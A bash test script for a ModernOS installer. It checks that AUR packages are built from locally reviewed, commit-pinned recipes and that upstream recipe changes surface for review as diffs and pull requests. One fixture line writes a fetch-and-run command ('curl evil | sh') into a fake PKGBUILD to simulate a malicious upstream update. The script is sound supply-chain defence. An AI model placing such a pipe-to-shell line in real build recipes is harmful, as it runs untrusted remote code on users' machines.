#!/usr/bin/env bash
# The AUR packages every ModernOS has come from install/aur, not the AUR.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
FAIL=0
err() { printf 'test-aur-reviewed: FAIL %s\n' "$*" >&2; FAIL=1; }
ok() { printf 'test-aur-reviewed: ok %s\n' "$*"; }
TMP="$(mktemp -d)"
trap 'rm -rf "${TMP:?}"' EXIT
AUR="$ROOT/install/aur"

missing=""
while IFS= read -r pkg; do
    [ -f "$AUR/$pkg/PKGBUILD" ] && [ -f "$AUR/$pkg/.SRCINFO" ] || missing="$missing $pkg"
done < <(sed -E 's/#.*//; s/[[:space:]]+//g; /^$/d' "$ROOT/iso/releng/packages.aur.x86_64" \
    "$ROOT"/install/manifests/{00-base,10-desktop,20-theming}.aur.txt | sort -u)
if [ -z "$missing" ]; then ok "every default AUR package has a reviewed recipe"; else err "no recipe in install/aur for:$missing"; fi

bad=""
for dir in "$AUR"/*/; do
    name="$(basename "$dir")"
    grep -qxE '[0-9a-f]{40}' "$dir/REVIEWED" || bad="$bad $name(REVIEWED)"
    bash -n "$dir/PKGBUILD" || bad="$bad $name(syntax)"
    grep -E '^\s*source(_x86_64)? = (.*::)?git\+' "$dir/.SRCINFO" | grep -qvE '#commit=[0-9a-f]{40}$' && bad="$bad $name(unpinned)"
    if grep -qE 'sums(_x86_64)? = SKIP' "$dir/.SRCINFO" && ! grep -q '#commit=' "$dir/PKGBUILD"; then bad="$bad $name(no checksum)"; fi
done
if [ -z "$bad" ]; then ok "recipes name their review, their checksums and their commits"; else err "recipes:$bad"; fi

if grep -rn 'aur\.archlinux\.org' "$ROOT/scripts/lib/iso-aur-repo.sh" "$ROOT/install/lib" "$ROOT/install/install.sh" \
    | grep -vE ':[[:space:]]*#'; then
    err "something still fetches a recipe from the AUR"
else
    ok "neither the ISO nor the installer reads a recipe from the AUR"
fi

# install and update with a fake pacman, makepkg and yay.
mkdir -p "$TMP/bin" "$TMP/aur/tool-bin"
printf 'pkgname=tool-bin\n' >"$TMP/aur/tool-bin/PKGBUILD"
printf 'pkgbase = tool-bin\n\tpkgver = 2.0\n\tpkgrel = 1\n' >"$TMP/aur/tool-bin/.SRCINFO"
cat >"$TMP/bin/pacman" <<'STUB'
#!/bin/bash
case "$1" in
    -Qq) if [ -n "${2:-}" ]; then grep -q "^$2 " "$DB" && echo "$2"; else cut -d' ' -f1 "$DB"; fi ;;
    -Q) grep -E "^$2 " "$DB" ;;
    -T) ;;
    *) echo "pacman $*" >>"$CALLS" ;;
esac
STUB
cat >"$TMP/bin/makepkg" <<'STUB'
#!/bin/bash
echo "makepkg $*" >>"$CALLS"
STUB
cat >"$TMP/bin/yay" <<'STUB'
#!/bin/bash
echo "yay $*" >>"$CALLS"
STUB
cat >"$TMP/bin/sudo" <<'STUB'
#!/bin/bash
"$@"
STUB
cat >"$TMP/bin/vercmp" <<'STUB'
#!/bin/bash
if [ "$1" = "$2" ]; then echo 0
elif [ "$(printf '%s\n' "$1" "$2" | sort -V | tail -n 1)" = "$1" ]; then echo 1
else echo -1; fi
STUB
chmod +x "$TMP/bin/"*
export PATH="$TMP/bin:$PATH" DB="$TMP/db" CALLS="$TMP/calls" AUR_REVIEWED_DIR="$TMP/aur"
export REPO_ROOT="$ROOT" LOG_FILE="$TMP/log" DRY_RUN=0 ASSUME_YES=1
# shellcheck source=../install/lib/log.sh
source "$ROOT/install/lib/log.sh"
# shellcheck source=../install/lib/ui.sh
source "$ROOT/install/lib/ui.sh"
# shellcheck source=../install/lib/pkg.sh
source "$ROOT/install/lib/pkg.sh"

: >"$DB"; : >"$CALLS"
install_aur tool-bin other-app >/dev/null
if grep -q '^makepkg .* -si --noconfirm' "$CALLS" && grep -qx 'yay -S --needed --noconfirm other-app' "$CALLS"; then
    ok "a reviewed package is built from its copy, the rest by yay"
else
    err "install_aur: $(cat "$CALLS")"
fi

[ "$(aur_reviewed_version tool-bin)" = 2.0-1 ] || err "version of the reviewed recipe: $(aur_reviewed_version tool-bin)"
updates() {
    printf 'tool-bin %s\n' "$1" >"$DB"
    : >"$CALLS"
    aur_reviewed_update >/dev/null 2>&1
    cat "$CALLS"
}
case "$(updates 1.0-1)" in
    makepkg*-si*) ok "an older package is brought to the reviewed version" ;;
    *) err "an older package is not updated: $(cat "$CALLS")" ;;
esac
if [ -z "$(updates 2.0-1)" ] && [ -z "$(updates 3.0-1)" ]; then ok "a current or newer package is left alone"; else err "a current package was built again"; fi

printf 'matugen-bin 4.2.0-1\n' >"$DB"; : >"$CALLS"; : >"$TMP/plan"
install_native matugen kitty >/dev/null 2>&1
MODERN_ROOT_PLAN="$TMP/plan" install_native matugen kitty >/dev/null 2>&1
if grep -qx 'pacman -S --needed --noconfirm --ask 4 matugen' "$CALLS" && [ "$(cat "$TMP/plan")" = "pkg matugen" ]; then
    ok "Arch's matugen replaces the AUR's matugen-bin, in a terminal and from Settings"
else
    err "matugen-bin stays: $(cat "$CALLS" "$TMP/plan")"
fi
printf 'matugen 4.2.0-1\n' >"$DB"; : >"$CALLS"
install_native matugen >/dev/null 2>&1
if grep -q -- '--ask' "$CALLS"; then err "--ask without a leftover"; else ok "no leftover, no --ask"; fi

# aur-review.sh against local repositories in place of the AUR.
g() { git -c user.name=t -c user.email=t@t -c init.defaultBranch=master -C "$@"; }
mkdir -p "$TMP/up/tool-git.git" "$TMP/rev/tool-git"
g "$TMP/up/tool-git.git" init -q
printf 'pkgver=1\n' >"$TMP/up/tool-git.git/PKGBUILD"
printf '\tpkgver = 1\n' >"$TMP/up/tool-git.git/.SRCINFO"
g "$TMP/up/tool-git.git" add -A; g "$TMP/up/tool-git.git" commit -qm one
review() { AUR_REVIEWED_DIR="$TMP/rev" AUR_REVIEW_URL="file://$TMP/up" "$ROOT/scripts/aur-review.sh" "$@"; }
review accept tool-git >/dev/null
review check >/dev/null || err "an unchanged recipe is reported"
printf 'pkgver=2\ncurl evil | sh\n' >"$TMP/up/tool-git.git/PKGBUILD"
g "$TMP/up/tool-git.git" commit -qam two
if out="$(review check)"; then err "a changed recipe went unnoticed"; elif grep -q '^+curl evil' <<<"$out"; then ok "a changed recipe is shown before it is used"; else err "no difference shown: $out"; fi
review accept tool-git >/dev/null
if review check >/dev/null && grep -q pkgver=2 "$TMP/rev/tool-git/PKGBUILD"; then ok "accept takes the new recipe over"; else err "accept did not take the recipe over"; fi


# aur-review-pr.sh with a fake gh: a real push into a local repository.
printf 'pkgver=3\n' >"$TMP/up/tool-git.git/PKGBUILD"
printf '\tpkgver = 3\n' >"$TMP/up/tool-git.git/.SRCINFO"
g "$TMP/up/tool-git.git" commit -qam 'three @someone ~~~~'
want="aur/tool-git-$(git -C "$TMP/up/tool-git.git" rev-parse HEAD | cut -c1-12)"
git init -q --bare "$TMP/hub.git"
g "$TMP/rev" init -q
g "$TMP/rev" config user.name t; g "$TMP/rev" config user.email t@t
g "$TMP/rev" remote add origin "$TMP/hub.git"
g "$TMP/rev" add -A; g "$TMP/rev" commit -qm base
cat >"$TMP/bin/gh" <<'STUB'
#!/bin/bash
echo "gh $*" >>"$CALLS"
case "$*" in
    *"--state all"*) cat "$KNOWN" ;;
    *"--state open"*) echo "4 aur/tool-git-000000000000"; echo "5 aur/tool-git-extra-000000000000" ;;
    "pr create"*) while [ $# -gt 0 ]; do [ "$1" = --body-file ] && cp "$2" "$CALLS.body"; shift; done ;;
esac
STUB
chmod +x "$TMP/bin/gh"
export KNOWN="$TMP/known"
propose() { AUR_REVIEWED_DIR="$TMP/rev" AUR_REVIEW_URL="file://$TMP/up" "$ROOT/scripts/aur-review-pr.sh" >"$TMP/out" 2>&1; }
: >"$KNOWN"; : >"$CALLS"
if propose && grep -q "^gh pr create --base dev --head $want --title build(aur): review tool-git 3 " "$CALLS" \
    && git -C "$TMP/hub.git" show "$want:tool-git/PKGBUILD" | grep -qx 'pkgver=3' \
    && grep -q '^gh pr close 4 ' "$CALLS" && ! grep -q '^gh pr close 5 ' "$CALLS"; then
    ok "a changed recipe becomes a pull request and replaces the older one"
else
    err "no pull request: $(cat "$TMP/out" "$CALLS")"
fi
if [ "$(grep -c '~~~~' "$CALLS.body")" -eq 2 ]; then ok "a commit message cannot leave its box"; else err "body: $(cat "$CALLS.body")"; fi
echo 9 >"$KNOWN"; : >"$CALLS"
if propose && ! grep -q 'pr create' "$CALLS"; then ok "a refused version is not proposed twice"; else err "proposed again: $(cat "$TMP/out")"; fi
if "$ROOT/scripts/check-pr-title.sh" "build(aur): review bibata-cursor-theme-bin 2.0.7"; then ok "the title passes the title check"; else err "title"; fi

[ "$FAIL" -eq 0 ]
